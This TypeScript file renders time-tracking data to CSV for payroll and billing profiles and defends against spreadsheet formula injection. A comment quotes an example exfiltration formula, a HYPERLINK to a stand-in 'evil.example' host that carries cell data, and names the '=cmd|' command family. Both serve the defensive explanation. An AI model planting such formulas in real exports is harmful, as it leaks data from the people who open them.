import type Database from 'better-sqlite3';
import { RATE_SQL } from './rates.js';
import { billableCents } from '../shared/time.js';
import {
  isDateField,
  isHoursField,
  isMoneyField,
  type DateFormat,
  type ExportColumn,
  type ExportProfile,
  type HoursFormat,
  type MoneyFormat,
} from './export-profiles.js';

/**
 * The declarative CSV render engine. It knows the three scopes, the
 * documented field set and the money/hours/date formats — and nothing
 * about any particular payroll or billing system. Every format-specific
 * decision lives in an EXPORT_PROFILES entry (export-profiles.ts); this
 * file never changes to add a profile.
 *
 * A "record" is a flat map of field → raw value. Money fields hold
 * integer CENTS, hours fields hold integer MINUTES (formatted to decimal
 * hours), everything else holds its literal value. Crucially, money is
 * computed from exact minutes, NOT from the rounded decimal hours — so
 * the payroll hours rounding never leaks into the billing amount.
 */

type Cell = string | number | null;
type Record_ = Map<string, Cell>;

function formatMoney(cents: number, format: MoneyFormat | undefined): string {
  switch (format ?? 'cents') {
    case 'cents':
      return String(cents);
    case 'decimal-dot':
      return (cents / 100).toFixed(2);
    case 'decimal-comma':
      return (cents / 100).toFixed(2).replace('.', ',');
  }
}

function formatHours(minutes: number, format: HoursFormat | undefined): string {
  const text = (minutes / 60).toFixed(2);
  return (format ?? 'dot') === 'comma' ? text.replace('.', ',') : text;
}

function formatDate(iso: string, format: DateFormat | undefined): string {
  const date = iso.slice(0, 10);
  const [y, m, d] = date.split('-') as [string, string, string];
  switch (format ?? 'iso') {
    case 'iso':
      return date;
    case 'dmy-dot':
      return `${d}.${m}.${y}`;
    case 'ymd-compact':
      return `${y}${m}${d}`;
  }
}

function cellValue(column: ExportColumn, record: Record_): string {
  const raw = record.get(column.field) ?? null;
  if (raw === null || raw === undefined) return '';
  if (isMoneyField(column.field)) return formatMoney(raw as number, column.money);
  if (isHoursField(column.field)) return formatHours(raw as number, column.hours);
  if (isDateField(column.field)) return formatDate(raw as string, column.date);
  return String(raw);
}

/**
 * Neutralize spreadsheet formula injection (CWE-1236).
 *
 * Excel, LibreOffice Calc and Google Sheets evaluate any cell whose text
 * begins with `=`, `+`, `-`, `@`, a tab or a CR as a formula. RFC-4180
 * quoting below does NOT stop that — the quotes are stripped as the file is
 * parsed, and the cell is interpreted afterwards. Every column here carries
 * text somebody typed into this application, so a supplier or employee named
 * `=HYPERLINK("https://evil.example/?d="&A1,"Open")` becomes a live
 * exfiltration link the moment an operator opens the export, and the
 * `=cmd|'/c ...'!A1` family reaches further than that on Windows.
 *
 * A leading apostrophe forces the cell to text in all three programs and is
 * the standard mitigation. Plain numbers are exempt so `-42` stays a number:
 * a lone minus sign cannot start a formula, only an expression can.
 */
const FORMULA_LEAD = /^[=+\-@\t\r]/;
const PLAIN_NUMBER = /^-?\d+(?:[.,]\d+)?$/;

function neutralizeFormula(value: string): string {
  if (PLAIN_NUMBER.test(value)) return value;
  // A German Excel splits at the semicolon, not at the comma: "x;=cmd…" opens
  // as two cells, the second a formula. Quotes inside such a cell mean nothing
  // to it either, so a line break in the text starts a cell as well.
  const inner = value.replace(/(?!^[\t\r])([;\t\r\n])(?=[=+\-@])/g, "$1'");
  return FORMULA_LEAD.test(value) ? `'${inner}` : inner;
}

export function escapeCell(raw: string, delimiter: string): string {
  const value = neutralizeFormula(raw);
  if (value.includes('"') || value.includes(delimiter) || /[\n\r]/.test(value)) {
    return `"${value.replaceAll('"', '""')}"`;
  }
  return value;
}

interface RangeEntry {
  employee_id: number;
  employee_name: string;
  employee_email: string | null;
  project_id: number;
  project_name: string;
  client: string | null;
  task_name: string | null;
  entry_date: string;
  minutes: number;
  billable: number;
  rate_cents: number;
  note: string | null;
}

/** All entries in [from, to] joined with their labels, ordered for the DETAIL dump. */
function rangeEntries(db: Database.Database, from: string, to: string): RangeEntry[] {
  return db
    .prepare(
      `SELECT te.employee_id, e.name AS employee_name, e.email AS employee_email,
              te.project_id, p.name AS project_name, p.client AS client, ${RATE_SQL} AS rate_cents,
              t.name AS task_name, te.entry_date, te.minutes, te.billable, te.note
       FROM time_entries te
       JOIN employees e ON e.id = te.employee_id
       JOIN projects p ON p.id = te.project_id
       LEFT JOIN tasks t ON t.id = te.task_id
       WHERE te.entry_date BETWEEN ? AND ?
       ORDER BY te.entry_date, e.name, te.id`,
    )
    .all(from, to) as RangeEntry[];
}

function amountOf(entry: RangeEntry): number {
  return entry.billable === 1 ? billableCents(entry.minutes, entry.rate_cents) : 0;
}

function employeeRecords(entries: RangeEntry[], from: string, to: string): Record_[] {
  const map = new Map<number, Record_>();
  for (const e of entries) {
    let r = map.get(e.employee_id);
    if (!r) {
      r = new Map<string, Cell>([
        ['employee_name', e.employee_name],
        ['employee_email', e.employee_email],
        ['period_start', from],
        ['period_end', to],
        ['total_minutes', 0],
        ['total_hours', 0],
        ['billable_hours', 0],
        ['nonbillable_hours', 0],
        ['entry_count', 0],
      ]);
      map.set(e.employee_id, r);
    }
    r.set('total_minutes', (r.get('total_minutes') as number) + e.minutes);
    r.set('total_hours', (r.get('total_hours') as number) + e.minutes);
    if (e.billable === 1) r.set('billable_hours', (r.get('billable_hours') as number) + e.minutes);
    else r.set('nonbillable_hours', (r.get('nonbillable_hours') as number) + e.minutes);
    r.set('entry_count', (r.get('entry_count') as number) + 1);
  }
  return [...map.entries()]
    .sort((a, b) => String(a[1].get('employee_name')).localeCompare(String(b[1].get('employee_name'))))
    .map(([, r]) => r);
}

/**
 * One row per project — and per rate, when it changed within the period: hours
 * times rate has to be the amount on every line somebody bills from.
 */
function projectRecords(entries: RangeEntry[], from: string, to: string): Record_[] {
  const map = new Map<string, Record_>();
  for (const e of entries) {
    const key = `${e.project_id}|${e.rate_cents}`;
    let r = map.get(key);
    if (!r) {
      r = new Map<string, Cell>([
        ['client', e.client],
        ['project_name', e.project_name],
        ['period_start', from],
        ['period_end', to],
        ['total_hours', 0],
        ['billable_hours', 0],
        ['rate_cents', e.rate_cents],
        ['billable_cents', 0],
        ['entry_count', 0],
      ]);
      map.set(key, r);
    }
    r.set('total_hours', (r.get('total_hours') as number) + e.minutes);
    if (e.billable === 1) r.set('billable_hours', (r.get('billable_hours') as number) + e.minutes);
    r.set('billable_cents', (r.get('billable_cents') as number) + amountOf(e));
    r.set('entry_count', (r.get('entry_count') as number) + 1);
  }
  return [...map.entries()]
    .sort((a, b) => String(a[1].get('project_name')).localeCompare(String(b[1].get('project_name'))))
    .map(([, r]) => r);
}

function entryRecords(entries: RangeEntry[]): Record_[] {
  return entries.map(
    (e) =>
      new Map<string, Cell>([
        ['entry_date', e.entry_date],
        ['employee_name', e.employee_name],
        ['client', e.client],
        ['project_name', e.project_name],
        ['task_name', e.task_name],
        ['minutes', e.minutes],
        ['hours', e.minutes],
        ['billable', e.billable === 1 ? 'yes' : 'no'],
        ['rate_cents', e.rate_cents],
        ['billable_cents', amountOf(e)],
        ['note', e.note],
      ]),
  );
}

/**
 * Render every entry in the inclusive date range through a profile:
 * RFC-4180-style CSV, CRLF line endings, header row first. The row
 * granularity is the profile's scope (per employee / project / entry).
 */
export function exportRange(
  db: Database.Database,
  profile: ExportProfile,
  from: string,
  to: string,
): string {
  const entries = rangeEntries(db, from, to);
  const records =
    profile.scope === 'employee'
      ? employeeRecords(entries, from, to)
      : profile.scope === 'project'
        ? projectRecords(entries, from, to)
        : entryRecords(entries);

  const rows: string[] = [
    profile.columns.map((c) => escapeCell(c.header, profile.delimiter)).join(profile.delimiter),
  ];
  for (const record of records) {
    rows.push(
      profile.columns
        .map((column) => escapeCell(cellValue(column, record), profile.delimiter))
        .join(profile.delimiter),
    );
  }
  return rows.join('\r\n') + '\r\n';
}
